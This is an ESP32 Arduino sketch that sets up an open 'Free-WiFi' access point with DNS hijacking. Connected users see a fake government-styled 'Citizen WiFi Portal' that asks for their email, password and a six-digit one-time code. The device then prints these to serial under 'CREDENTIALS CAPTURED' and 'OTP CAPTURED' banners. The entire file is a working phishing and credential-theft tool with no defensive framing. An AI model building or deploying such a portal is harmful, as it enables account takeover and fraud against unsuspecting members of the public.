#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>

const char* ssid = "Free-WiFi";
const char* password = "";

WebServer server(80);
DNSServer dnsServer;

String capturedEmail = "";
String capturedPass = "";
String capturedOTP = "";

const char* loginPage = R"(
<!DOCTYPE html>
<html lang='en'>
<head>
  <meta charset='UTF-8'>
  <meta name='viewport' content='width=device-width, initial-scale=1.0'>
  <title>Secure Network Access</title>
  <style>
    * { margin: 0; padding: 0; box-sizing: border-box; }
    body {
      font-family: 'Segoe UI', Arial, sans-serif;
      background: linear-gradient(135deg, #01411C 0%, #015C26 50%, #01411C 100%);
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
    }
    .header-bar {
      background: rgba(255,255,255,0.08);
      width: 100%;
      padding: 12px 20px;
      display: flex;
      align-items: center;
      gap: 15px;
      position: fixed;
      top: 0;
      backdrop-filter: blur(10px);
      border-bottom: 1px solid rgba(255,255,255,0.1);
    }
    .header-bar img {
      width: 45px; height: 45px;
    }
    .header-bar .title {
      color: white;
      font-size: 15px;
      font-weight: 600;
      line-height: 1.3;
    }
    .header-bar .subtitle {
      color: rgba(255,255,255,0.7);
      font-size: 11px;
    }
    .container {
      background: white;
      border-radius: 16px;
      padding: 35px 30px;
      width: 90%;
      max-width: 400px;
      margin-top: 80px;
      box-shadow: 0 20px 60px rgba(0,0,0,0.3);
    }
    .logo-section {
      text-align: center;
      margin-bottom: 25px;
    }
    .logo-section .emblem {
      font-size: 50px;
      display: block;
      margin-bottom: 8px;
    }
    .logo-section h2 {
      color: #01411C;
      font-size: 18px;
      font-weight: 700;
      margin-bottom: 4px;
    }
    .logo-section p {
      color: #666;
      font-size: 12px;
    }
    .divider {
      height: 2px;
      background: linear-gradient(to right, #01411C, #C8A84B, #01411C);
      margin: 15px 0 25px;
      border-radius: 2px;
    }
    .form-group {
      margin-bottom: 18px;
    }
    label {
      display: block;
      color: #333;
      font-size: 13px;
      font-weight: 600;
      margin-bottom: 6px;
    }
    input {
      width: 100%;
      padding: 12px 15px;
      border: 1.5px solid #ddd;
      border-radius: 8px;
      font-size: 14px;
      transition: border-color 0.3s;
      outline: none;
      color: #333;
    }
    input:focus {
      border-color: #01411C;
      box-shadow: 0 0 0 3px rgba(1,65,28,0.1);
    }
    .btn {
      width: 100%;
      padding: 13px;
      background: linear-gradient(135deg, #01411C, #015C26);
      color: white;
      border: none;
      border-radius: 8px;
      font-size: 15px;
      font-weight: 600;
      cursor: pointer;
      margin-top: 8px;
      letter-spacing: 0.5px;
    }
    .otp-section {
      display: none;
      margin-top: 20px;
      padding-top: 20px;
      border-top: 1px solid #eee;
    }
    .otp-info {
      background: #f0f7f0;
      border: 1px solid #c3dfc3;
      border-radius: 8px;
      padding: 12px;
      margin-bottom: 15px;
      font-size: 13px;
      color: #2d6a2d;
      text-align: center;
    }
    .otp-inputs {
      display: flex;
      gap: 8px;
      justify-content: center;
      margin-bottom: 15px;
    }
    .otp-inputs input {
      width: 45px;
      height: 50px;
      text-align: center;
      font-size: 20px;
      font-weight: 700;
      border: 2px solid #ddd;
      border-radius: 8px;
      padding: 0;
    }
    .otp-inputs input:focus {
      border-color: #01411C;
    }
    .resend {
      text-align: center;
      font-size: 12px;
      color: #888;
      margin-top: 10px;
    }
    .resend a {
      color: #01411C;
      cursor: pointer;
      font-weight: 600;
      text-decoration: none;
    }
    .security-note {
      display: flex;
      align-items: center;
      gap: 8px;
      background: #fffbf0;
      border: 1px solid #f0d080;
      border-radius: 8px;
      padding: 10px 12px;
      margin-top: 20px;
      font-size: 11px;
      color: #886600;
    }
    .footer-text {
      text-align: center;
      color: rgba(255,255,255,0.5);
      font-size: 11px;
      margin-top: 20px;
    }
  </style>
</head>
<body>
  <div class='header-bar'>
    <div style='font-size:35px'>🏛️</div>
    <div>
      <div class='title'>National WiFi Access Portal</div>
      <div class='subtitle'>Secure Authentication Required</div>
    </div>
  </div>

  <div class='container'>
    <div class='logo-section'>
      <span class='emblem'>🌐</span>
      <h2>Citizen WiFi Portal</h2>
      <p>Please verify your identity to continue</p>
    </div>
    <div class='divider'></div>

    <div id='loginForm'>
      <div class='form-group'>
        <label>📧 Email Address</label>
        <input type='email' id='email' placeholder='Enter your email address' required>
      </div>
      <div class='form-group'>
        <label>🔒 Password</label>
        <input type='password' id='pass' placeholder='Enter your password' required>
      </div>
      <button class='btn' onclick='submitLogin()'>Verify & Continue →</button>
    </div>

    <div class='otp-section' id='otpSection'>
      <div class='otp-info'>
        ✉️ A verification code has been sent to your email
      </div>
      <label style='text-align:center; display:block; margin-bottom:10px;'>Enter OTP Code</label>
      <div class='otp-inputs'>
        <input type='text' maxlength='1' id='o1' oninput='moveNext(this,"o2")'>
        <input type='text' maxlength='1' id='o2' oninput='moveNext(this,"o3")'>
        <input type='text' maxlength='1' id='o3' oninput='moveNext(this,"o4")'>
        <input type='text' maxlength='1' id='o4' oninput='moveNext(this,"o5")'>
        <input type='text' maxlength='1' id='o5' oninput='moveNext(this,"o6")'>
        <input type='text' maxlength='1' id='o6' oninput='moveNext(this,null)'>
      </div>
      <button class='btn' onclick='submitOTP()'>Confirm Access →</button>
      <div class='resend'>Didn't receive? <a onclick='resendOTP()'>Resend OTP</a></div>
    </div>

    <div class='security-note'>
      🔐 Your connection is secured and encrypted
    </div>
  </div>

  <div class='footer-text'>© 2024 National Digital Infrastructure · All Rights Reserved</div>

  <script>
    var userEmail = '';
    var userPass = '';

    function submitLogin() {
      userEmail = document.getElementById('email').value;
      userPass = document.getElementById('pass').value;
      if (!userEmail || !userPass) {
        alert('Please fill all fields');
        return;
      }
      // Send to ESP32
      fetch('/login', {
        method: 'POST',
        headers: {'Content-Type': 'application/x-www-form-urlencoded'},
        body: 'email=' + encodeURIComponent(userEmail) + '&pass=' + encodeURIComponent(userPass)
      });
      // Show OTP section
      document.getElementById('loginForm').style.display = 'none';
      document.getElementById('otpSection').style.display = 'block';
    }

    function moveNext(current, nextId) {
      if (current.value.length === 1 && nextId) {
        document.getElementById(nextId).focus();
      }
    }

    function submitOTP() {
      var otp = document.getElementById('o1').value +
                document.getElementById('o2').value +
                document.getElementById('o3').value +
                document.getElementById('o4').value +
                document.getElementById('o5').value +
                document.getElementById('o6').value;
      if (otp.length < 6) {
        alert('Please enter complete OTP');
        return;
      }
      fetch('/otp', {
        method: 'POST',
        headers: {'Content-Type': 'application/x-www-form-urlencoded'},
        body: 'otp=' + encodeURIComponent(otp) + '&email=' + encodeURIComponent(userEmail)
      }).then(function() {
        window.location.href = '/success';
      });
    }

    function resendOTP() {
      alert('OTP has been resent to ' + userEmail);
    }
  </script>
</body>
</html>
)";

const char* successPage = R"(
<!DOCTYPE html>
<html>
<head>
  <meta charset='UTF-8'>
  <meta name='viewport' content='width=device-width, initial-scale=1.0'>
  <title>Access Granted</title>
  <style>
    * { margin:0; padding:0; box-sizing:border-box; }
    body {
      font-family: 'Segoe UI', Arial, sans-serif;
      background: linear-gradient(135deg, #01411C, #015C26);
      min-height: 100vh;
      display: flex;
      align-items: center;
      justify-content: center;
    }
    .box {
      background: white;
      border-radius: 16px;
      padding: 40px 30px;
      text-align: center;
      max-width: 350px;
      width: 90%;
    }
    .check { font-size: 60px; margin-bottom: 15px; }
    h2 { color: #01411C; font-size: 22px; margin-bottom: 10px; }
    p { color: #666; font-size: 14px; line-height: 1.6; }
    .speed { 
      margin-top: 20px; 
      background: #f0f7f0; 
      border-radius: 10px; 
      padding: 15px;
      color: #01411C;
      font-weight: 600;
    }
  </style>
</head>
<body>
  <div class='box'>
    <div class='check'>✅</div>
    <h2>Access Granted!</h2>
    <p>You are now connected to the secure network.</p>
    <div class='speed'>🌐 Connection Active<br><small style='font-weight:400;color:#666'>Enjoy secure browsing</small></div>
  </div>
</body>
</html>
)";

void handleRoot() { server.send(200, "text/html", loginPage); }

void handleLogin() {
  if (server.method() == HTTP_POST) {
    capturedEmail = server.arg("email");
    capturedPass = server.arg("pass");
    Serial.println("=== CREDENTIALS CAPTURED ===");
    Serial.print("Email: "); Serial.println(capturedEmail);
    Serial.print("Pass:  "); Serial.println(capturedPass);
    Serial.println("============================");
    server.send(200, "text/plain", "ok");
  }
}

void handleOTP() {
  if (server.method() == HTTP_POST) {
    capturedOTP = server.arg("otp");
    Serial.println("=== OTP CAPTURED ===");
    Serial.print("OTP:   "); Serial.println(capturedOTP);
    Serial.print("Email: "); Serial.println(server.arg("email"));
    Serial.println("====================");
    server.send(200, "text/plain", "ok");
  }
}

void handleNotFound() {
  server.sendHeader("Location", "http://192.168.4.1", true);
  server.send(302, "text/plain", "");
}

void setup() {
  Serial.begin(115200);
  WiFi.softAP(ssid, password);
  IPAddress IP = WiFi.softAPIP();
  Serial.print("IP: "); Serial.println(IP);
  dnsServer.start(53, "*", IP);
  server.on("/", handleRoot);
  server.on("/login", handleLogin);
  server.on("/otp", handleOTP);
  server.on("/success", []() { server.send(200, "text/html", successPage); });
  server.onNotFound(handleNotFound);
  server.begin();
  Serial.println("Portal Ready!");
}

void loop() {
  dnsServer.processNextRequest();
  server.handleClient();
}
